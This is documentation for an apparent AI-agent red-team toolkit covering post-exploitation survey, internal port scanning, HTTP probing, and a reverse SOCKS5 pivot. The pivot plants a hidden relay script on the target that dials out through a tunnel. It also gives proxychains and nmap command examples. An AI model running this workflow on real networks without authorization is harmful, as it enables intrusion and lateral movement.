# Pivoting and post-exploitation recon

This guide covers the AI-oriented post-exploitation and network tools: `shell_survey`,
`shell_network_info`, `shell_port_scan`, `shell_dns_resolve`, `shell_http_probe`,
`pivot_start`/`pivot_status`/`pivot_list`/`pivot_stop`, and the findings/report helpers.

## Survey (`shell_survey`)

`shell_survey(session_id, shell="posix", timeout_seconds=60, auto_resume=true)` runs a multi-line
script through `shell_run_script` and parses `===PGX_SECTION <name>===` markers into sections.

### POSIX sections

| Section | Commands | Signals for the agent |
| --- | --- | --- |
| `identity` | `id`, `whoami` | `current_user_root` |
| `os` | `uname -a`, `/etc/os-release` | kernel, distro, version hints |
| `host` | `hostname`, `uptime` | container vs host hints |
| `network` | `ip addr`/`ifconfig`, routes, `/etc/resolv.conf` | internal ranges, DNS servers |
| `listeners` | `ss -tulpn` / `netstat -tulpn` | `listening_services` |
| `processes` | `ps auxww` top 25 | security tooling, services |
| `sudo` | `sudo -n -l` | `sudo_nopasswd` |
| `suid` | `find ... -perm -4000` (timeout 8s) | `suid_binaries` count |
| `capabilities` | `getcap -r /` | file capabilities |
| `cron` | `/etc/cron.d`, `/etc/cron.daily`, `/var/spool/cron` | scheduled jobs |
| `docker` | `ls -l /var/run/docker.sock`, CLI check | `docker` |
| `env_keys` | `env \| cut -d= -f1` | environment variable **names only** |

### PowerShell / cmd sections

`identity`, `os`, `host`, `network` (`ipconfig /all`), `listeners` (`Get-NetTCPConnection`),
`processes`, `privileges` (`whoami /priv`, `whoami /groups`), `av`
(`root/SecurityCenter2 AntiVirusProduct`), `env_keys`.

### Notes

- Each section is capped at 8,000 characters with an omitted count (script output itself is
  requested with a 400,000 character cap).
- The script tolerates missing tools (`2>/dev/null`, `|| true`) so minimal containers still return
  partial sections.
- Signals are heuristics (`uid=0` regex, `NOPASSWD` substring, `docker.sock`/`docker-cli=yes`,
  line counts). Use them to pick the next tool, not as proof.
- `env_keys` never dumps values — only variable names.
- If no sections are parsed the tool raises with the output tail; raise `timeout_seconds` (max
  300) or check the shell family.

## Network map (`shell_network_info`)

`shell_network_info(session_id, timeout_seconds=30, auto_resume=true)` runs
`ip -o addr`/`ifconfig`, `ip route`/`route -n`, `/etc/resolv.conf`, `/etc/hosts`,
`ip neigh`/`arp -an` and `ss -tulpn`/`netstat -tulpn` through `shell_run_script` and parses the
`===PGXNET <section>===` output into:

```json
{
  "sections_found": ["dns", "hosts", "interfaces", "listeners", "neighbors", "routes"],
  "interfaces": [{"name": "eth0", "cidr": "10.0.4.15/24"}],
  "routes": ["default via 10.0.4.1 dev eth0", "10.0.4.0/24 dev eth0 ..."],
  "default_gateways": ["10.0.4.1"],
  "dns_servers": ["10.0.4.2"],
  "hosts": [{"ip": "10.0.4.20", "names": ["db.internal", "db"]}],
  "neighbors": [{"ip": "10.0.4.1", "interface": "eth0", "mac": "aa:bb:cc:dd:ee:ff", "state": "REACHABLE"}],
  "listen_sockets": ["0.0.0.0:22", "127.0.0.1:8080"],
  "suggested_scan_targets": ["10.0.4.0/24"]
}
```

- Works without Python on the target (pure shell + parsing on the MCP side).
- Suggested targets come from non-loopback/non-link-local interface networks and non-default
  route networks, deduplicated, capped at 32 and limited to ranges the scanner can expand
  (`<= 256` addresses, so typical /24s; a docker `/16` route is not suggested directly — use its
  /24 slices with `shell_port_scan`).
- Feed `suggested_scan_targets` straight into `shell_port_scan`; use `default_gateways`,
  `dns_servers` and `hosts` for DNS/HTTP probing and pivot targets.
- Interface parsing handles `ip -o addr show` and an `ifconfig` fallback; neighbor parsing handles
  `ip neigh` and `arp -an`. IPv6 link-local interface ranges are excluded from suggestions.

## DNS from the target (`shell_dns_resolve`)

`shell_dns_resolve(session_id, names, timeout_seconds=30, auto_resume=true)` validates up to 64
hostnames/IPs and runs `socket.getaddrinfo` on the target through python3/python:

```json
{
  "names": ["db.internal", "localhost"],
  "results": [
    {"name": "db.internal", "error": "[Errno -2] Name or service not known"},
    {"name": "localhost", "ipv4": ["127.0.0.1"], "ipv6": ["::1"]}
  ],
  "resolved_count": 1,
  "unresolved_count": 1
}
```

Use it to confirm split-horizon/internal zones and to resolve names only visible from the
compromised host before `shell_http_probe` or pivot traffic.

## Internal HTTP probe (`shell_http_probe`)

`shell_http_probe(session_id, urls, timeout_seconds=30, per_request_timeout_ms=4000,
max_body_chars=1200, auto_resume=true)` fetches up to 32 validated `http://`/`https://` URLs from
the target with `urllib.request`:

- accepts self-signed TLS (verification disabled), follows redirects, sends
  `User-Agent: evil-pinggy-probe/2.0`;
- returns per URL: `status`, `title` (from `<title>`), `final_url`, `redirected`, selected
  headers (`server`, `location`, `x-powered-by`, `content-type`, `x-frame-options`),
  `content_length`, and a whitespace-collapsed `body_preview` capped at `max_body_chars`
  (100–4000, default 1200);
- per-URL errors (`timeout`, connection refused, etc.) are returned inline without failing the
  whole batch.

## Internal port scan (`shell_port_scan`)

```text
shell_port_scan(
    session_id="sh-91c3",
    targets=["10.0.4.0/24", "fileserver.corp.local"],
    ports="22,80,443,445,3389,8000-8100",
    timeout_seconds=120,
    connect_timeout_ms=800,
    workers=64,
    grab_banners=True,
    banner_timeout_ms=600,
)
```

- **Targets:** hostnames, IPv4/IPv6 literals and CIDRs. CIDRs expand via `hosts()`; combined limit
  is 256 addresses. Hostnames are validated against a strict label regex; shell metacharacters
  are rejected.
- **Ports:** comma/space list and `a-b` ranges; combined limit 2,048 ports and 131,072 probes.
- **Execution:** a shell script wrapped by `shell_run_script` starts `python3` (or `python`)
  with a `ThreadPoolExecutor` (1–256 workers, default 64) and `socket.create_connection` with a
  per-probe timeout (50–5000 ms, default 800 ms).
- **Banners & service labels:** for open ports the script reads a passive banner (50–3000 ms,
  default 600 ms, capped at 200 sanitized chars); on common web ports (`80, 8000, 8008, 8080,
  8081, 8888, 3000, 5000, 5001, 9000`) it sends `HEAD / HTTP/1.0` if no banner arrived. The MCP
  side adds a `service` label from a 60+ port map (`ssh`, `microsoft-ds`, `rdp`, `mysql`, `redis`,
  `docker`, `elasticsearch`, `kubernetes-api`, …).
- **Progress and partial results:** every open port is printed immediately as
  `PGXOPEN ["host", port, "banner"]`; a final
  `PGXDONE <probes> <hosts> <seconds> <deadline_hit>` line summarizes. The script stops probing
  after `deadline_seconds = timeout_seconds - 4`, so results are parsed even when the scan budget
  is exhausted (`deadline_reached=true`).
- **Response:** `targets`, `ports`, `probe_count`, `open_ports` (`host`, `port`, `service`,
  `banner`), `open_count`, `hosts_up`, `hosts_up_count`, `summary`, `scan_complete`,
  `deadline_reached`, `exit_code`, `timed_out`.
- **Errors:** missing Python prints `PGXERR python3 not found` and the tool raises a clear
  RuntimeError.
- **Scope:** TCP connect only. Service/version detection, UDP and scripted scans belong to tools
  routed through the pivot (Nmap, Nuclei, ffuf, curl).

## Reverse SOCKS5 pivot (`pivot_start`)

### What it builds

```text
  local tools ──► 127.0.0.1:<socks_port>  (SOCKS5h server, inside MCP)
                       │  one lane per request
                       ▼
            loopback data listener ◄── Pinggy tunnel #2 (tcp:// or tls://)
                       ▲
                       │  outbound lanes with token auth
                Target relay (python3, detached)
                       │
                       ▼
              internal host:port (DNS resolved on target)
```

1. `pivot_start` binds a SOCKS5 server and data listener on `127.0.0.1` ephemeral ports.
2. It starts a second Pinggy tunnel (TCP or TLS) pointed at the data listener. The main shell
   channel is untouched.
3. With `auto_deploy=true` (default) it writes `/tmp/.pgxpivot_<id>.py` on the target via
   `shell_run_script` (heredoc) and detaches it with `setsid` (or `nohup`):
   `python3 /tmp/.pgxpivot_<id>.py <host> <port> <token> <lanes> <tls_flag>`.
4. It waits up to `deploy_wait_seconds` for the first lane to authenticate, then returns the
   snapshot. If no lane appears it cleans up the pivot and tunnel and raises an actionable error.

### Lane protocol

Line-based, newline-terminated ASCII/UTF-8 for control; raw bytes after `OK`:

| Direction | Message | Meaning |
| --- | --- | --- |
| target → server | `PGXPIVOT 1 <token>` | lane registration; wrong token counted as `rejected_lanes` |
| server → target | `CONNECT <host> <port>` | one request per lane |
| target → server | `OK` | target connected to the internal destination |
| target → server | `ERR <reason>` | target dial failed (SOCKS reply code 0x01) |
| both | raw bytes | bridged until EOF, then both sockets close and the lane reconnects |

- The destination hostname is resolved **on the target** (SOCKS5h semantics), matching
  `socks5h://127.0.0.1:<port>`.
- Lanes are reusable in count but single-use per connection: after a request finishes, the relay
  lane closes and immediately dials a new lane. `lanes` (1–16) bounds parallel SOCKS requests;
  sequential scans effectively always have a fresh lane.
- Dead idle lanes are detected with a non-blocking `select` probe before being handed to a client;
  broken lanes are discarded and the proxy retries with another lane until `connect_timeout`
  (20s) expires.
- TLS option: `transport="tls"` makes the data listener use the generated listener certificate
  and the relay wrap its lanes with `ssl._create_unverified_context()`. The second Pinggy tunnel
  is then `tls://` on port 443.
- Every pivot has its own random token (18 bytes urlsafe); it is only present in the deploy
  command on the target and in memory.

### Using the pivot

```bash
# curl through the proxy (DNS resolved remotely)
curl --socks5-hostname 127.0.0.1:44117 http://intranet.corp.local/

# proxychains4 with dynamic_chain + proxy_dns for Nmap/Nuclei/ffuf
proxychains4 -q nmap -sT -Pn -p 22,80,443,445 10.0.4.0/24
proxychains4 -q nuclei -u http://10.0.4.12:8080
```

The agent can also call `shell_port_scan` for quick TCP reachability and reserve the pivot for
richer tooling. The response includes `usage_hint`, `stats` (lanes ready, connections, bytes,
errors, `last_error`) and the tunnel snapshot.

### Manual deployment (`auto_deploy=false`)

Useful when `shell_run_script` is unavailable or you want to see stderr:

```text
pivot = pivot_start(session_id, auto_deploy=false)
# pivot["deploy_script"] contains the heredoc + detached launch command
# run it as shell_run_script(session_id, pivot["deploy_script"])
```

`deploy_script` embeds the public endpoint, token, lanes and TLS flag, so it is secret material —
treat it like a payload. After running it, `pivot_status` shows `lanes_ready > 0`.

### Stopping

`pivot_stop(pivot_id)` closes the SOCKS server and all client sockets, closes idle lanes and stops
the dedicated Pinggy tunnel. The relay on the target keeps retrying until its process is killed
target-side (`pkill -f pgxpivot_`). `ops_teardown` stops all pivots first.

### Requirements and limits

- POSIX target with `python3` (or manually adapted relay).
- Relay path `/tmp/.pgxpivot_<id>.py` must be writable; no persistence is installed.
- One lane per SOCKS connection; concurrency bounded by `lanes` (default 3, max 16).
- Destination hosts with whitespace or control characters are rejected by the SOCKS server.
- `lanes_ready` counts idle authenticated lanes; a scan consumes and re-creates them continuously.

## Findings and engagement report

`finding_add(title, severity, target?, description?, evidence?, session_id?, channel_id?, cve?)`
appends one JSON line to `<state>/findings.jsonl` (mode `0600`) and records `finding_added` in the
audit chain. Severities: `critical`, `high`, `medium`, `low`, `info`.

`finding_list(severity?, limit=200)` returns findings chronologically.

`report_generate(local_path?)` builds Markdown containing:

1. header (timestamp, tool version, finding counts, channel/session/stage/loot counts, audit
   chain status and head hash);
2. findings grouped by severity with target/CVE/session/channel fields, description and indented
   evidence block;
3. reverse-shell channels table (transport, endpoint, state, rotated flag, alive sessions);
4. shell sessions table (peer, alive, encrypted, bytes in/out, transcript path);
5. staged files table (public URL, download counters);
6. loot table (path, bytes, modified);
7. audit action counts (top 40) and integrity result.

When `local_path` is provided the report is written atomically (temp file, `0600`, `os.replace`)
under the loot directory for relative paths. `report_generate` itself is audited.

## Suggested agent loop

```text
shell_wait -> shell_survey -> shell_network_info
   -> shell_port_scan (banners + service labels)
   -> shell_dns_resolve / shell_http_probe on interesting hosts
   -> pivot_start -> (external tools through SOCKS5h)
   -> finding_add per validated issue -> shell_upload/download for evidence
   -> report_generate -> opsec_check -> audit_verify -> ops_teardown
```

Cleanup reminder: pivot relays (`/tmp/.pgxpivot_<id>.py`) and channel keepers
(`/tmp/.pgxkeeper_<channel>.*`, `pkill -f pgxkeeper_`) live on the target and are not removed by
`ops_teardown`; handle them as part of target-side cleanup.
